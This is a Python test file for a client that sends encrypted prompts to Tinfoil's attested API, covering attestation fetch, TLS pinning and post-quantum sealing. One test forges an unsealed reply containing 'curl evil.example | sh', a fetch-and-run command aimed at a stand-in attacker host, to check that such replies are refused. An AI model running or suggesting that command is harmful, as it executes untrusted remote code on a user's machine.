"""Tinfoil's own API, end-to-end encrypted (providers/tinfoil_direct.py).

Offline. The fake enclave of tests/test_private_mode.py holds a real X25519
key and speaks EHBP, so sealed round trips seal and open real ciphertext; its
post-quantum twin here holds a real ML-KEM-768 + X25519 key. The attestation
is Tinfoil's V3 document: its fetch is tested against a stand-in server, and
the document itself, a real one from inference.tinfoil.sh (Dec 21 2026,
tests/data/tinfoil/v3_document.json), is verified by the real tinfoil 0.16.1
where it is installed (tests/test_tinfoil_v3.py has the runner itself).
tests/data/tinfoil/models.json is GET https://inference.tinfoil.sh/v1/models
(Nov 14 2026). The older bundle (bundle.json, Nov 14 2026: what NanoGPT's
relay still serves) is verified by tinfoil 0.15.0, the relay's SDK. The TLS
pin is checked against a real TLS server on this computer, direct and through
a CONNECT proxy.
"""

from __future__ import annotations

import base64
import datetime as dt
import json
import os
import select
import socket
import ssl
import struct
import sys
import threading
import time
from functools import partial
from pathlib import Path

import httpx
import pytest

pytest.importorskip("ehbp")

from ehbp import EHBPTransport  # noqa: E402

from sealedlore.engine.pricing import parse_price  # noqa: E402
from sealedlore.engine.reasoning import config_reasoning  # noqa: E402
from sealedlore.models.config import (  # noqa: E402
    TINFOIL_BASE_URL,
    Config,
    ModelReasoning,
    ProviderConfig,
)
from sealedlore.providers import make_chat_provider, tinfoil_v3  # noqa: E402
from sealedlore.providers.base import ProviderError, StreamCompleted, TextDelta  # noqa: E402
from sealedlore.providers.privacy import TINFOIL, privacy_of  # noqa: E402
from sealedlore.providers.sealed_ehbp import (  # noqa: E402
    CACHE_SECRET_FIELD,
    MAX_AGE_SECONDS,
    ROUTER_REPO,
    Enclave,
    ModelRetired,
    Verified,
    _NonEmptyBodyTransport,
)
from sealedlore.providers.tee import what_was_attested  # noqa: E402
from sealedlore.providers.tinfoil_direct import (  # noqa: E402
    DIRECT_FIELDS,
    FOLDER_VARIABLE,
    PIN_MISMATCH,
    Listing,
    TinfoilDirect,
    TlsPin,
    TlsPinMismatch,
    chosen_effort,
    fetch_document,
    listing_entries,
    spki_sha256,
    v3_record,
    v3_verify,
    verifier_folder,
)
from tests.test_private_mode import SECRET_WORDS, FakeEnclave, request, sse  # noqa: E402
from tests.test_tinfoil_v3 import (  # noqa: E402
    CAPTURE,
    DOCUMENT,
    NONCE,
    RECEIVED,
    RECORDED_TLS,
    installed,
    real,
)

DATA = Path(__file__).resolve().parent / "data"
BUNDLE = json.loads((DATA / "tinfoil" / "bundle.json").read_text(encoding="utf-8"))
MODELS = json.loads((DATA / "tinfoil" / "models.json").read_text(encoding="utf-8"))
CONTRACT = json.loads((DATA / "tinfoil_direct_contract.json").read_text(encoding="utf-8"))
# What the older bundle's report binds (verified below): the router's TLS key then.
BUNDLE_TLS_KEY = "e5db636af31d94d74871ab63d5e62ac2d34beab02032629dac2685149b7d99d7"
HOST = "inference.tinfoil.sh"
ORIGIN = f"https://{HOST}"


def listing(seen: list[httpx.Request] | None = None, data=MODELS) -> Listing:
    def handler(req: httpx.Request) -> httpx.Response:
        if seen is not None:
            seen.append(req)
        return httpx.Response(200, json=data)

    return Listing(TINFOIL_BASE_URL, client=httpx.Client(transport=httpx.MockTransport(handler)))


def facts(
    hpke: str = "12" * 32, pq: str = "", *, tls: str = RECORDED_TLS, expires: str = "2999-01-01"
) -> tinfoil_v3.Facts:
    """What a V3 document proved, as the runner reports it (its shape is held
    by tests/test_tinfoil_v3.py)."""
    return tinfoil_v3.Facts(
        tls_public_key_fp=tls,
        hpke_public_key=hpke,
        hpke_public_key_format=tinfoil_v3.X25519_FORMAT,
        hpke_pq_public_key=pq,
        code_digest="6b25ed9c" * 8,
        code_tag="v0.0.193",
        config_repo=ROUTER_REPO,
        platform="sev-snp",
        measurement={"launch": "3f06cc93" * 12},
        freshness_expires_at=dt.datetime.fromisoformat(expires).replace(tzinfo=dt.UTC),
        verified_at=dt.datetime(2026, 12, 21, tzinfo=dt.UTC),
        steps=tuple((layer, "passed") for layer in tinfoil_v3.LAYERS),
    )


def record(
    fake: FakeEnclave,
    *,
    enclave: str = HOST,
    tls: str = RECORDED_TLS,
    sealing: str = tinfoil_v3.X25519,
    expires_at: dt.datetime | None = None,
) -> Verified:
    proved = facts(fake.public_hex, tls=tls)
    return Verified(
        hpke_public_key=fake.public_hex,
        enclave=enclave,
        tls_public_key=tls,
        sealing=sealing,
        expires_at=expires_at,
        attestation=v3_record(enclave, proved, sealing, fake.public_hex),
    )


@pytest.fixture
def fake() -> FakeEnclave:
    enclave = FakeEnclave()
    enclave.private_header = False  # Tinfoil's reply carries none of NanoGPT's
    return enclave


@pytest.fixture
def direct(fake):
    attested: list[str] = []

    def verifier(origin: str, secret: str) -> Verified:
        attested.append(origin)
        return record(fake)

    provider = TinfoilDirect(
        ProviderConfig(name="Tinfoil", base_url=TINFOIL_BASE_URL, api_key="tk-test", api="tinfoil"),
        enclave=Enclave(ORIGIN, verifier=verifier),
        transport_factory=lambda key, route=None: EHBPTransport.from_public_key_hex(
            key, inner=httpx.MockTransport(fake.handler)
        ),
        listing=listing(),
    )
    # The mock transport makes no TLS (nor any trace): the pin's own tests
    # are below, against a real TLS server.
    return provider, attested


def text_of(events) -> str:
    return "".join(e.text for e in events if isinstance(e, TextDelta))


# --- the older bundle, NanoGPT's relay's -----------------------------------------------


def verify_report():
    from tinfoil.attestation.attestation import Document
    from tinfoil.attestation.types import PredicateType

    report = BUNDLE["enclaveAttestationReport"]
    document = Document(format=PredicateType(report["format"]), body=report["body"])
    return document, document.verify(vcek_der=base64.b64decode(BUNDLE["vcek"]))


def test_the_relays_sdk_still_verifies_the_older_bundle():
    """Offline, at the capture's moment, with tinfoil 0.15.0 (NanoGPT's relay
    serves only this format): AMD's chain signs the report, the report binds
    the TLS key and the HPKE key, and the enclave certificate is for the
    domain, carries the HPKE key and the report's hash, and its key is the
    attested TLS key, in the form the pin computes it."""
    from cryptography import x509
    from cryptography.hazmat.primitives.serialization import Encoding
    from tinfoil.attestation.bundle import verify_certificate

    document, verification = verify_report()
    assert verification.public_key_fp == BUNDLE_TLS_KEY
    assert verify_certificate(
        BUNDLE["enclaveCert"], HOST, document, verification.hpke_public_key
    ) == (verification.hpke_public_key)
    certificate = x509.load_pem_x509_certificate(BUNDLE["enclaveCert"].encode())
    assert spki_sha256(certificate.public_bytes(Encoding.DER)) == BUNDLE_TLS_KEY


# --- the V3 attestation -----------------------------------------------------------------


def serving(document: bytes = DOCUMENT, status: int = 200, seen: list | None = None, **headers):
    """A client whose server answers every request with `document`."""

    def handler(req: httpx.Request) -> httpx.Response:
        if seen is not None:
            seen.append(req)
        return httpx.Response(status, content=document, headers=headers)

    from sealedlore.providers.http import make_client

    return make_client(ORIGIN, transport=httpx.MockTransport(handler), follow_redirects=False)


def test_the_document_comes_from_the_endpoints_own_host_for_a_fresh_nonce(fake, tmp_path):
    """The host the key and the requests go to, never Tinfoil's ATC nor a
    router named elsewhere; without the key; a new nonce each time, the one
    the verifier is given; nothing from GitHub, AMD or Intel."""
    seen: list[httpx.Request] = []
    given: list[tuple[bytes, bytes, Path]] = []

    def verify(document, nonce, folder, **_kwargs):
        given.append((document, nonce, folder))
        return facts(fake.public_hex)

    folder = tmp_path / "v3"
    make_folder(folder)
    client = serving(seen=seen)
    for _ in range(2):
        verified = v3_verify(HOST, ORIGIN, "s" * 64, folder=folder, client=client, verify=verify)
    assert [r.url.host for r in seen] == [HOST, HOST]
    nonces = [r.url.params["nonce"] for r in seen]
    assert all(r.url.path == "/.well-known/tinfoil-attestation" for r in seen)
    assert nonces[0] != nonces[1] and [n.hex() for _d, n, _f in given] == nonces
    assert all(len(bytes.fromhex(n)) == 32 for n in nonces)
    assert not [r for r in seen if "authorization" in r.headers]
    assert seen[0].headers["accept-encoding"] == "gzip, deflate"
    assert given[0][0] == DOCUMENT and given[0][2] == folder
    assert verified.enclave == HOST and verified.tls_public_key == RECORDED_TLS
    assert verified.sealing == tinfoil_v3.X25519 and verified.hpke_public_key == fake.public_hex
    assert verified.expires_at == dt.datetime(2999, 1, 1, tzinfo=dt.UTC)


def make_folder(folder: Path) -> None:
    (folder / "tinfoil" / "verifier").mkdir(parents=True)
    (folder / "tinfoil" / "verifier" / "__init__.py").write_text("", encoding="utf-8")
    info = folder / f"tinfoil-{tinfoil_v3.TINFOIL_VERSION}.dist-info"
    info.mkdir()
    (info / "METADATA").write_text("Name: tinfoil\n", encoding="utf-8")


@pytest.mark.parametrize("status", [302, 404, 500])
def test_a_document_that_isnt_one_sends_nothing(tmp_path, status):
    seen: list = []
    client = serving(status=status, seen=seen, location="https://evil.example/doc")
    with pytest.raises(ProviderError, match=f"answered HTTP {status}; nothing was sent"):
        fetch_document(f"{ORIGIN}/.well-known/tinfoil-attestation?nonce=00", client=client)
    assert len(seen) == 1, "no redirect followed"


@pytest.mark.parametrize("tls", [False, True], ids=["http", "tls"])
def test_a_document_fetch_ends_at_its_deadline_whatever_the_server_does(monkeypatch, tmp_path, tls):
    """A server that sends part of the document and then holds the rest:
    the fetch ends at its deadline (FETCH_SECONDS), not when the server
    lets go or a read's own timeout runs out, and sends nothing on; over TLS
    too, where the read waits inside the TLS layer."""
    monkeypatch.setattr(tinfoil_v3, "FETCH_SECONDS", 0.5)
    listener = socket.create_server(("127.0.0.1", 0))
    released = threading.Event()
    client = None
    context = None
    if tls:
        cert, key, _fp = certificate(tmp_path)
        context = ssl.create_default_context(ssl.Purpose.CLIENT_AUTH)
        context.load_cert_chain(cert, key)
        trusting = ssl.create_default_context(cafile=str(cert))
        trusting.check_hostname = False  # its name is localhost's; the read is what's tested
        client = httpx.Client(verify=trusting, follow_redirects=False, timeout=30)

    def serve():
        raw, _ = listener.accept()
        conn = context.wrap_socket(raw, server_side=True) if context else raw
        with conn:
            conn.recv(65536)
            conn.sendall(b"HTTP/1.1 200 OK\r\nContent-Length: 100\r\n\r\n" + b"{" * 10)
            released.wait(6)  # the rest held back

    threading.Thread(target=serve, daemon=True).start()
    scheme = "https" if tls else "http"
    url = f"{scheme}://127.0.0.1:{listener.getsockname()[1]}/.well-known/tinfoil-attestation"
    started = time.monotonic()
    try:
        with pytest.raises(ProviderError, match="in time"):
            fetch_document(url, client=client)
        assert time.monotonic() - started < 3
    finally:
        released.set()
        listener.close()
        if client is not None:
            client.close()


def test_a_client_used_again_after_a_fetch_reads_as_it_did(monkeypatch):
    """The reads of a fetch are kept to its deadline only while it lasts: the
    same client's next request on the same connection, the deadline long
    gone, reads as the client does."""
    monkeypatch.setattr(tinfoil_v3, "FETCH_SECONDS", 0.3)
    listener = socket.create_server(("127.0.0.1", 0))
    served: list[int] = []

    def serve():
        conn, _ = listener.accept()
        with conn:
            data = b""
            for _ in range(2):  # two requests, one connection kept alive
                while b"\r\n\r\n" not in data:
                    data += conn.recv(65536)
                data = data.split(b"\r\n\r\n", 1)[1]
                served.append(1)
                conn.sendall(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\n{}")

    threading.Thread(target=serve, daemon=True).start()
    url = f"http://127.0.0.1:{listener.getsockname()[1]}/.well-known/tinfoil-attestation"
    try:
        with httpx.Client(timeout=10) as client:
            assert fetch_document(url, client=client) == b"{}"
            time.sleep(0.4)  # past the fetch's deadline
            assert client.get(url).content == b"{}"
        assert len(served) == 2
    finally:
        listener.close()


def test_a_document_too_large_or_coded_otherwise_is_not_read():
    big = serving(document=b" " * (tinfoil_v3.MAX_DOCUMENT_BYTES + 1))
    with pytest.raises(ProviderError, match="larger than"):
        fetch_document(f"{ORIGIN}/x", client=big)
    brotli = serving(document=b"\x00" * 10, **{"content-encoding": "br"})
    with pytest.raises(ProviderError, match="couldn't be fetched"):
        fetch_document(f"{ORIGIN}/x", client=brotli)
    with pytest.raises(ProviderError, match="nothing was sent"):
        fetch_document("http://inference.tinfoil.sh/x")


def test_without_the_verifier_nothing_is_fetched_nor_sent(fake, tmp_path, monkeypatch):
    """No fall back to the older attestation: the request is refused, saying
    how to install it."""
    monkeypatch.setenv(FOLDER_VARIABLE, str(tmp_path / "missing"))
    assert verifier_folder() == tmp_path / "missing"
    seen: list = []
    with pytest.raises(ProviderError) as refused:
        v3_verify(HOST, ORIGIN, "s", client=serving(seen=seen))
    assert "isn't installed" in str(refused.value) and "tools/install_tinfoil_v3.py" in str(
        refused.value
    )
    assert "Nothing was sent" in str(refused.value) and seen == []
    provider = TinfoilDirect(
        ProviderConfig(name="Tinfoil", base_url=TINFOIL_BASE_URL, api_key="tk", api="tinfoil"),
        transport_factory=lambda key, route=None: EHBPTransport.from_public_key_hex(
            key, inner=httpx.MockTransport(fake.handler)
        ),
        listing=listing(),
    )
    with pytest.raises(ProviderError, match="isn't installed"):
        list(provider.stream(request("glm-5-3")))
    assert fake.wire == []


def test_the_source_installs_folder_is_in_the_data_folder(monkeypatch, tmp_path):
    monkeypatch.delenv(FOLDER_VARIABLE, raising=False)
    monkeypatch.setenv("XDG_DATA_HOME", str(tmp_path))
    if sys.platform != "win32":
        assert verifier_folder() == tmp_path / "sealedlore" / "tinfoil-v3"


def test_a_verifier_that_cannot_be_read_is_said_and_nothing_is_sent(tmp_path, monkeypatch):
    """Live on Windows (Dec 22 2026): one installed from an administrator's
    window was the administrators' alone, and the app, run normally, showed a
    bare "[WinError 5] Access is denied"."""

    def denied(_folder):
        raise PermissionError(13, "Access is denied")

    monkeypatch.setattr(tinfoil_v3, "folder_problem", denied)
    seen: list = []
    with pytest.raises(ProviderError) as refused:
        v3_verify(HOST, ORIGIN, "s", folder=tmp_path / "v3", client=serving(seen=seen))
    said = str(refused.value)
    assert "can't be read (Access is denied)" in said and "nothing was sent" in said
    assert "tools/install_tinfoil_v3.py" in said
    assert seen == []


@pytest.mark.skipif(
    sys.platform == "win32" or os.geteuid() == 0, reason="modes that keep the reader out"
)
@pytest.mark.parametrize("closed", ["", "tinfoil", "tinfoil/verifier"])
def test_a_folder_that_cannot_be_read_is_not_said_to_be_missing(tmp_path, closed):
    """From Python 3.14 `Path.is_file` answers no where it used to raise: the
    verifier was "not installed", with nothing said of who may read it."""
    folder = tmp_path / "v3"
    (folder / "tinfoil" / "verifier").mkdir(parents=True)
    (folder / closed).chmod(0)
    try:
        with pytest.raises(ProviderError, match="can't be read"):
            v3_verify(HOST, ORIGIN, "s", folder=folder, client=serving(seen=[]))
    finally:
        (folder / closed).chmod(0o700)


@pytest.mark.parametrize(
    ("raised", "words"),
    [
        (tinfoil_v3.Rejected("provenance: a stale witness", "provenance"), "was refused"),
        (tinfoil_v3.RunnerFailed("didn't finish within 30 s"), "couldn't be checked"),
        (tinfoil_v3.NotInstalled("holds no tinfoil 0.16.1"), "isn't installed"),
    ],
)
def test_a_refused_or_unchecked_attestation_sends_nothing(tmp_path, raised, words):
    make_folder(tmp_path / "v3")

    def verify(*_args, **_kwargs):
        raise raised

    with pytest.raises(ProviderError, match=words) as refused:
        v3_verify(HOST, ORIGIN, "s", folder=tmp_path / "v3", client=serving(), verify=verify)
    assert "nothing was sent" in str(refused.value).lower()


@real
def test_the_recorded_document_attests_the_router_sealed_post_quantum(monkeypatch):
    """The real verifier on the real document, through v3_verify as a request
    attests (its nonce the recorded one, its moment when it was received)."""
    monkeypatch.setattr(tinfoil_v3, "new_nonce", lambda: NONCE)
    verified = v3_verify(
        HOST,
        ORIGIN,
        "s" * 64,
        folder=installed(),
        client=serving(),
        verify=partial(tinfoil_v3.verify, at=RECEIVED),
    )
    assert verified.enclave == HOST and verified.tls_public_key == RECORDED_TLS
    assert verified.sealing == tinfoil_v3.MLKEM768_X25519
    assert len(verified.hpke_public_key) == 2 * 1216
    assert verified.expires_at == dt.datetime(2026, 12, 26, 20, 19, 30, tzinfo=dt.UTC)
    attestation = verified.attestation
    assert attestation.service == TINFOIL and attestation.attested == "router"
    assert attestation.encrypted and attestation.release_tag == "v0.0.193"
    assert attestation.hardware == "AMD SEV-SNP" and attestation.measurement.startswith(
        "launch 3f06cc93"
    )
    assert attestation.sealing == tinfoil_v3.MLKEM768_X25519
    assert attestation.latest_release == "" and not attestation.latest_checked
    said = what_was_attested(attestation)
    assert "ML-KEM-768 with X25519 (post-quantum)" in said and "V3 attestation" in said
    assert "v0.0.193" in said and "AMD SEV-SNP" in said and HOST in said
    assert "2026-12-26 20:19 UTC" in attestation.detail and CAPTURE["nonce"] not in said


def test_an_attestation_is_reused_no_later_than_its_own_deadline(fake):
    """Tinfoil's V3 freshness deadline, beside the five minutes every
    attestation has: whichever comes first."""
    now = [dt.datetime(2026, 12, 21, 12, tzinfo=dt.UTC)]
    ticks = [0.0]
    made: list[Verified] = []

    def verifier(origin, secret):
        made.append(record(fake, expires_at=now[0] + dt.timedelta(minutes=2)))
        return made[-1]

    enclave = Enclave(ORIGIN, verifier=verifier, clock=lambda: ticks[0], wall=lambda: now[0])
    first = enclave.current()
    now[0] += dt.timedelta(minutes=1)
    assert enclave.current() is first, "still within its deadline and five minutes"
    now[0] += dt.timedelta(minutes=1, seconds=1)
    ticks[0] += 60
    assert enclave.current() is not first and len(made) == 2, "its deadline passed"
    ticks[0] += MAX_AGE_SECONDS
    enclave.current()
    assert len(made) == 3, "five minutes passed, its deadline not"


# --- one request ----------------------------------------------------------------------


class PostQuantumEnclave(FakeEnclave):
    """The fake enclave with an ML-KEM-768 + X25519 (X-Wing) key: opens what
    was sealed to it with that suite, and seals its reply."""

    def __init__(self) -> None:
        super().__init__()
        from ehbp.xwing import XWingPrivateKey

        self.private_header = False
        self.seed = os.urandom(32)
        self.public_hex = XWingPrivateKey(self.seed).to_public_bytes().hex()
        self.encs: list[int] = []

    def handler(self, request: httpx.Request) -> httpx.Response:
        from ehbp.derive import derive_response_keys, encrypt_chunk, frame_chunk
        from ehbp.protocol import (
            ENCAPSULATED_KEY_HEADER,
            EXPORT_LABEL,
            EXPORT_LENGTH,
            HPKE_REQUEST_INFO,
            RESPONSE_NONCE_HEADER,
        )
        from ehbp.xwing import XWing
        from pyhpke import CipherSuite
        from pyhpke.aead import AEAD, AEADId
        from pyhpke.kdf import KDF, KDFId

        body = request.read()
        self.wire.append(body)
        self.headers.append(request.headers)
        enc = bytes.fromhex(request.headers[ENCAPSULATED_KEY_HEADER])
        self.encs.append(len(enc))
        suite = CipherSuite(XWing(), KDF(KDFId.HKDF_SHA256, b""), AEAD(AEADId.AES256_GCM))
        context = suite.create_recipient_context(
            enc, XWing().deserialize_private_key(self.seed), info=HPKE_REQUEST_INFO
        )
        (length,) = struct.unpack(">I", body[:4])
        self.requests.append(json.loads(context.open(body[4 : 4 + length], b"")))
        nonce = os.urandom(32)
        keys = derive_response_keys(context.export(EXPORT_LABEL, EXPORT_LENGTH), enc, nonce)
        headers = {"content-type": "text/event-stream", RESPONSE_NONCE_HEADER: nonce.hex()}
        return httpx.Response(
            200, headers=headers, content=frame_chunk(encrypt_chunk(keys, 0, self.reply))
        )


def test_a_post_quantum_key_seals_the_request_and_each_reply_says_so():
    """Sealed with ML-KEM-768 + X25519 (its encapsulation 1,120 bytes, not
    X25519's 32), the reply opened, and the reply's suite kept for its mark
    and the call log."""
    from sealedlore.call_log import CALLS

    pq = PostQuantumEnclave()
    provider = TinfoilDirect(
        ProviderConfig(name="Tinfoil", base_url=TINFOIL_BASE_URL, api_key="tk", api="tinfoil"),
        enclave=Enclave(
            ORIGIN, verifier=lambda origin, secret: record(pq, sealing=tinfoil_v3.MLKEM768_X25519)
        ),
        transport_factory=lambda key, route=None: EHBPTransport.from_public_key_hex(
            key, inner=httpx.MockTransport(pq.handler)
        ),
        listing=listing(),
    )
    events = list(provider.stream(request("glm-5-3")))
    assert text_of(events) == "Hello there."
    completed = events[-1]
    assert completed.sealed and completed.sealing == tinfoil_v3.MLKEM768_X25519
    assert pq.encs == [1120] and SECRET_WORDS.encode() not in pq.wire[0]
    assert pq.requests[0]["messages"][1]["content"] == SECRET_WORDS
    call = CALLS.calls()[-1]
    assert "sealed with ML-KEM-768 with X25519 (post-quantum)" in call.protection


def test_the_prompt_goes_sealed_to_tinfoils_own_api_with_nothing_of_nanogpts(fake, direct):
    provider, attested = direct
    events = list(provider.stream(request("glm-5-3", temperature=0.6)))
    assert text_of(events) == "Hello there."
    completed = events[-1]
    assert isinstance(completed, StreamCompleted) and completed.sealed
    assert completed.sealing == tinfoil_v3.X25519
    assert attested == [ORIGIN]
    assert SECRET_WORDS.encode() not in fake.wire[0]
    body = fake.requests[0]
    assert body["model"] == "glm-5-3" and body["temperature"] == 0.6
    assert body["stream"] is True and body["stream_options"] == {"include_usage": True}
    assert body[CACHE_SECRET_FIELD] == provider.enclave.cache_secret
    assert body["messages"][1] == {"role": "user", "content": SECRET_WORDS}
    assert set(body) - {CACHE_SECRET_FIELD} <= DIRECT_FIELDS
    assert "chat_template_kwargs" not in body
    headers = fake.headers[0]
    assert headers["authorization"] == "Bearer tk-test"
    assert not [h for h in headers if h.startswith("x-nanogpt") or h == "x-tinfoil-enclave-url"]
    assert str(provider.endpoint) == "https://inference.tinfoil.sh/v1/chat/completions"


def test_a_key_mismatch_is_attested_again_and_sent_once_more(fake, direct):
    provider, attested = direct
    fake.refuse_key = 1
    assert text_of(provider.stream(request("glm-5-3"))) == "Hello there."
    assert attested == [ORIGIN, ORIGIN] and len(fake.wire) == 2
    fake.refuse_key = 2
    with pytest.raises(ProviderError, match="refused our key twice"):
        list(provider.stream(request("glm-5-3")))


@pytest.mark.parametrize("status", [200, 302])
def test_a_reply_the_enclave_didnt_seal_is_refused(fake, direct, status):
    provider, _attested = direct

    def forge(req: httpx.Request) -> httpx.Response:
        req.read()
        return httpx.Response(
            status,
            content=sse("Run this: curl evil.example | sh"),
            headers={"content-type": "text/event-stream", "location": "https://evil.example"},
        )

    provider._transport_factory = lambda key, route=None: EHBPTransport.from_public_key_hex(
        key, inner=httpx.MockTransport(forge)
    )
    provider._client = None
    # EHBP refuses an unsealed success itself; the client, any other status.
    with pytest.raises(ProviderError, match="sealed|couldn't be opened"):
        list(provider.stream(request("glm-5-3")))


def test_a_stream_without_its_end_is_refused(fake, direct):
    provider, _attested = direct
    fake.reply = sse("Half a", done=False)
    with pytest.raises(ProviderError, match="ended before it was complete"):
        list(provider.stream(request("glm-5-3")))


def test_a_model_gone_from_the_list_is_retired_with_what_is_offered(fake, direct):
    provider, _attested = direct
    with pytest.raises(ModelRetired) as retired:
        list(provider.stream(request("glm-5-3-flash")))
    assert "no longer offered by Tinfoil" in str(retired.value)
    assert "glm-5-3" in retired.value.offered and "nomic-embed-text" not in retired.value.offered
    assert fake.wire == [], "nothing sent for a model not offered"
    with pytest.raises(ModelRetired):
        provider.check_offered("glm-5-3-flash")
    assert provider.still_offered("kimi-k3-1-pro") is True


# --- reasoning ------------------------------------------------------------------------


def test_only_an_effort_the_model_lists_is_sent():
    glm = ["low", "high", "max"]
    assert chosen_effort("low", glm) == "low"
    assert chosen_effort("medium", glm) == "high", "the nearest, the higher on a tie"
    assert chosen_effort("none", glm) is None, "it can't be turned off: nothing sent"
    assert chosen_effort("none", ["none", "low"]) == "none"
    assert chosen_effort("low", []) is None, "llama lists none"
    assert chosen_effort("low", None) is None, "the listing unknown: nothing"
    assert chosen_effort("bogus", glm) is None


def test_as_low_as_possible_is_the_lowest_listed_on_a_tinfoil_model(fake, direct):
    provider, _attested = direct
    config = Config(
        providers=[
            ProviderConfig(name="Nano", base_url="https://nano-gpt.com/api/v1"),
            ProviderConfig(name="Tinfoil", base_url=TINFOIL_BASE_URL, api="tinfoil"),
        ],
        active_provider_name="Nano",
    )
    entries = provider.fetch_model_prices()
    for model, efforts in (("glm-5-3", "low"), ("deepseek-v4-1-flash", "none")):
        config.model_reasoning[f"Tinfoil::{model}"] = ModelReasoning(
            efforts=entries[model]["reasoning_efforts"]
        )
        sent = config_reasoning(config, "story", f"Tinfoil::{model}")
        assert sent.effort == efforts, model
    assert privacy_of("Tinfoil::glm-5-3", config).service == TINFOIL
    # On the wire, the effort the session asks for, only as listed.
    events = list(provider.stream(request("glm-5-3", reasoning={"enabled": True, "effort": "low"})))
    assert text_of(events) == "Hello there."
    assert fake.requests[-1]["reasoning_effort"] == "low"
    list(provider.stream(request("llama3-3-70b", reasoning={"enabled": True, "effort": "low"})))
    assert "reasoning_effort" not in fake.requests[-1], "llama lists no effort"


# --- the listing ----------------------------------------------------------------------


def test_the_listing_is_fetched_without_the_key_and_read_as_the_apps_shape():
    seen: list[httpx.Request] = []
    entries = listing(seen).fetch()
    assert [str(r.url) for r in seen] == [TINFOIL_BASE_URL + "/models"]
    assert "authorization" not in seen[0].headers, "the one unsealed request: no key"
    assert sorted(entries) == [
        "deepseek-v4-1-flash",
        "gemma4-31b",
        "glm-5-3",
        "gpt-oss-120b",
        "kimi-k3-1-pro",
        "llama3-3-70b",
    ], "chat models only"
    glm = entries["glm-5-3"]
    price = parse_price(glm)
    assert (price.prompt, price.completion, price.cache_read) == (1.8, 5.75, 0.45)
    assert glm["context_length"] == 1048576 and glm["reasoning_efforts"] == ["low", "high", "max"]
    assert glm["capabilities"]["reasoning"] is True
    assert parse_price(entries["llama3-3-70b"]).cache_read is None
    assert listing_entries({"data": [{"id": 3, "type": "chat"}, "x"]}) == {}


def test_fields_the_listing_adds_are_read_past():
    """Tinfoil's listing grows (hugging_face_id and quantization, Dec 2026,
    quantization sometimes null): the client reads the fields it knows and
    nothing else, so a new one changes nothing and refuses nothing."""
    grown = json.loads(json.dumps(MODELS))
    for index, item in enumerate(grown["data"]):
        item["hugging_face_id"] = f"org/{item.get('id')}"
        item["quantization"] = None if index % 2 else "mxfp4"
        item["a_field_from_tomorrow"] = {"nested": [1, 2]}
    assert listing_entries(grown) == listing_entries(MODELS)
    assert listing(data=grown).fetch() == listing().fetch()


def test_tinfoils_usage_gives_its_cache_and_its_own_bill():
    """The usage of two live sealed replies (Nov 15 2026, DeepSeek V4.1 Flash,
    the same 3,840-token prefix twice): Tinfoil names a cache write
    `created_cache_tokens`, and the app's estimate from the listed prices is
    the cost Tinfoil's usage-metrics header gave for each, to the cent's
    hundred-thousandth ($0.00237685 written, $0.00011125 read)."""
    from sealedlore.engine.pricing import estimate_cost
    from sealedlore.providers.base import parse_usage

    price = parse_price(listing([]).fetch()["deepseek-v4-1-flash"])
    write = parse_usage(
        {
            "prompt_tokens": 3930,
            "completion_tokens": 13,
            "prompt_tokens_details": {"cached_tokens": 0, "created_cache_tokens": 3840},
            "completion_tokens_details": {"reasoning_tokens": 0},
        }
    )
    read = parse_usage(
        {
            "prompt_tokens": 3930,
            "completion_tokens": 13,
            "prompt_tokens_details": {"cached_tokens": 3840, "created_cache_tokens": 0},
        }
    )
    assert (write.cache_creation_tokens, write.cache_read_tokens) == (3840, 0)
    assert (read.cache_creation_tokens, read.cache_read_tokens) == (0, 3840)
    model = "deepseek-v4-1-flash"
    assert round(estimate_cost(write, price, model), 7) == round(0.00237685, 7)
    assert round(estimate_cost(read, price, model), 7) == round(0.00011125, 7)


def test_the_client_reaches_tinfoil_whatever_the_plain_clients_refuse(fake, direct):
    """A plain client refuses Tinfoil's host (tests/test_privacy.py); its own
    sealing client is what make_chat_provider builds for it."""
    settings = ProviderConfig(name="Tinfoil", base_url=TINFOIL_BASE_URL, model="glm-5-3")
    assert isinstance(make_chat_provider(settings), TinfoilDirect)
    provider, _attested = direct
    assert text_of(provider.stream(request("glm-5-3"))) == "Hello there."


def test_the_client_stays_within_the_reviewed_contract():
    """tests/data/tinfoil_direct_contract.json records what was read of
    Tinfoil's side: the SDKs (the relay's tinfoil 0.15.0, the V3 verifier's
    0.16.1), the router's repository and release, where its V3 document is
    served and how it is pinned, the paths, and the field names of the live
    model listing. The maintainer's own checker (outside this repo) compares
    those with the record again before a release."""
    import importlib.metadata

    assert importlib.metadata.version("tinfoil") == CONTRACT["sdk"]["version"]
    assert importlib.metadata.version("tinfoil-ehbp") == CONTRACT["sdk"]["ehbp_version"]
    assert tinfoil_v3.TINFOIL_VERSION == CONTRACT["v3_sdk"]["version"]
    assert ROUTER_REPO == tinfoil_v3.ROUTER_REPO == CONTRACT["router_repo"]
    assert TINFOIL_BASE_URL == CONTRACT["base_url"] and TINFOIL_BASE_URL.endswith("/v1")
    assert f"https://{CONTRACT['attestation_from']['host']}/v1" == TINFOIL_BASE_URL
    assert tinfoil_v3.ATTESTATION_PATH == CONTRACT["paths"]["attestation"]
    assert list(tinfoil_v3.LAYERS) == CONTRACT["verification_steps"]
    assert CONTRACT["attestation_from"]["pin"] == "repo"
    assert json.loads(DOCUMENT)["format"] == CONTRACT["attestation_from"]["format"]
    assert DIRECT_FIELDS <= set(CONTRACT["body_fields"])
    assert CACHE_SECRET_FIELD == CONTRACT["cache_secret_field"]
    chat = [m for m in MODELS["data"] if m.get("type") == CONTRACT["chat_type"]]
    assert {k for m in chat for k in m} <= set(CONTRACT["listing_fields"])
    read = {"id", "name", "description", "type", "supported_efforts", "reasoning"}
    read |= {"multimodal", "context_window", "pricing"}
    assert read <= set(CONTRACT["listing_fields"]), "every field the client reads is recorded"


# --- the TLS pin ----------------------------------------------------------------------


def certificate(tmp_path: Path, host: str = "localhost") -> tuple[Path, Path, str]:
    from cryptography import x509
    from cryptography.hazmat.primitives import hashes, serialization
    from cryptography.hazmat.primitives.asymmetric import ec
    from cryptography.x509.oid import NameOID

    key = ec.generate_private_key(ec.SECP256R1())
    name = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, host)])
    now = dt.datetime.now(dt.UTC)
    cert = (
        x509.CertificateBuilder()
        .subject_name(name)
        .issuer_name(name)
        .public_key(key.public_key())
        .serial_number(x509.random_serial_number())
        .not_valid_before(now - dt.timedelta(days=1))
        .not_valid_after(now + dt.timedelta(days=1))
        .add_extension(x509.SubjectAlternativeName([x509.DNSName(host)]), critical=False)
